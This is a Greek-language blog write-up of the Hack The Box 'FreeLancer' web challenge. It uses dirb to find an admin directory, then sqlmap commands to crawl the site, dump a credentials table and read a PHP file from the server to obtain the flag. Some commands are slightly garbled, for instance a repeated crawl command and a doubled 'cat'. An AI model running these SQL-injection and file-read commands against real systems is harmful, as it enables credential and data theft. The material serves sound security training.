---
title: "FreeLancer"
description: "Σημειώσεις από το FreeLancer του Hack The Box, με τα ευρήματα της αναζήτησης και τα βήματα της πρόκλησης."
section: lab
date: "2020-09-22T10:00:00+03:00"
permalink: "/posts/FreeLancer/"
image:
  path: /assets/img/freelancer/dirb.webp
  alt: "Τα αποτελέσματα του dirb για τη σελίδα"
lab:
  platform: Hack The Box
  kind: challenge
  topic: Web
  tools: [dirb, sqlmap]
---

### dictionary attack
Τρέχουμε `dirb` ώστε να αποτκήσουμε όσο το δυνατόν περισσότερα στοιχεία για τον στόχο μας.
Από το `dirb` βλέπουμε το παρακάτω url
`http://docker.hackthebox.eu:31317/administrat/`

![Τα αποτελέσματα του dirb για τη σελίδα](/assets/img/freelancer/dirb.webp)

### SqlInjection
Έπειτα θα τρέξουμε τρέξουμε το `sqlmap`. 
1. Πρώτα θα κάνουμε crawl.
```shell
sqlmap -u  http://docker.hackthebox.eu:31625/ --crawl=2
```
μας φέρνει το εξής url `http://docker.hackthebox.eu:31625/portfolio.php?id=1`

![Το sqlmap καθώς διατρέχει τους συνδέσμους της σελίδας](/assets/img/freelancer/sqlmap-crawl.webp)

2. Μετά θα τρέξουμετο sqlmap πάλι ώστε να βρούμε τις databases.
```shell
sqlmap -u  http://docker.hackthebox.eu:31625/ --crawl=2
```

![Οι πίνακες της βάσης freelancer](/assets/img/freelancer/sqlmap-tables.webp)

Αφού βρίκαμε το table safeadmin που ανηκει στην βαση freelancer θα το τεστάρουμε να δούμε για πιθανούς χρήστες.
```shell
sqlmap -u http://docker.hackthebox.eu:31625/portfolio.php?id=1/ -T safeadmin --dump
```
οπως προκύπτει και απο την παρακάτω εικόνα πήραμε το όνομα χρήστη και έναν κρυπτογραφημένο κωδικό!!

![Τα περιεχόμενα του πίνακα safeadmin](/assets/img/freelancer/table.webp)

> Μέχρι στιγμής τρέξαμε `sqlmap` για να βρουμε χρήστη και κωδικο ωστε να μπορεσουμε να το χρησιμοποιησουμε στο url που βρίκαμε μέσω του `dirb` 

## Λίγο πιο δυσκολα μετά..
Μετά απο πολλες δοκιμασίες η λύση ήταν να ξανατρέξουμε το `dirb` στο directory administrat το οποιο μας έφερε το panel.php
```shell
dirb "http://docker.hackthebox.eu:31762/administrat/" -X.php
```

![Τα αποτελέσματα του dirb για αρχεία php](/assets/img/freelancer/dirb-php.webp)

Επειτα ξέροντας οτι το default directory  των αρχείων είναι το /var/www/html τρέχοντας ξανα mysql κατεβάζουμε το αρχειο panel.php
```shell
sqlmap -u http://docker.hackthebox.eu:31762/portfolio.php?id=1 --file-read=/var/www/html/administrat/panel.php
```

![Η έξοδος του sqlmap για το αρχείο panel.php](/assets/img/freelancer/sqlmap-file.webp)

```shell
cat cat '/home/kali/.local/share/sqlmap/output/docker.hackthebox.eu'
```

![Ο κώδικας του panel.php, με το flag καλυμμένο](/assets/img/freelancer/panel.webp)

 και βλέποντας μέσα στο αρχέιο μας δείνει το flag!!!
